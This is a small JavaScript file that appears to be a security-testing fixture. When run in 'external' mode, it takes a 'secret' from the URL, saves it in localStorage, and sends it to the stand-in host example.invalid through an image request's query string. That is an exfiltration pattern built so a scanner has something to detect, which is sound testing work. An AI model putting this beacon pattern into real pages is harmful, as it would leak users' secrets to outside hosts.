const input = document.querySelector('#case-input')
const output = document.querySelector('#output')
const evidence = document.querySelector('#evidence')

input.value = "ptk-runtime-evidence"

document.querySelector('#run-case').addEventListener('click', async () => {
  evidence.dataset.state = 'running'
  evidence.textContent = 'Running…'
  try {
    if (new URLSearchParams(location.search).get('mode') === 'external') { const params = new URLSearchParams(location.search);
    const secret = params.get('secret') || input.value;
    localStorage.setItem('ptkAtomicSessionForExternalRequest', secret);
    const selected = localStorage.getItem('ptkAtomicSessionForExternalRequest');
    const target = new URL('https://example.invalid/ptk-exfil-fixture');
    target.searchParams.set('value', selected);
    document.querySelector('#case-image').src = target.href;
    output.textContent = secret;
    evidence.textContent = 'Selected synthetic secret reached the external request API'; } else { document.querySelector('#case-image').src = new URL(location.pathname + '?ptk=' + encodeURIComponent(input.value), location.href).href;
    evidence.textContent = 'Value assigned to image request'; }
    evidence.dataset.state = 'complete'
  } catch (error) {
    evidence.dataset.state = 'boundary'
    evidence.textContent = 'Operation failed: ' + error.name + ': ' + error.message
  }
})
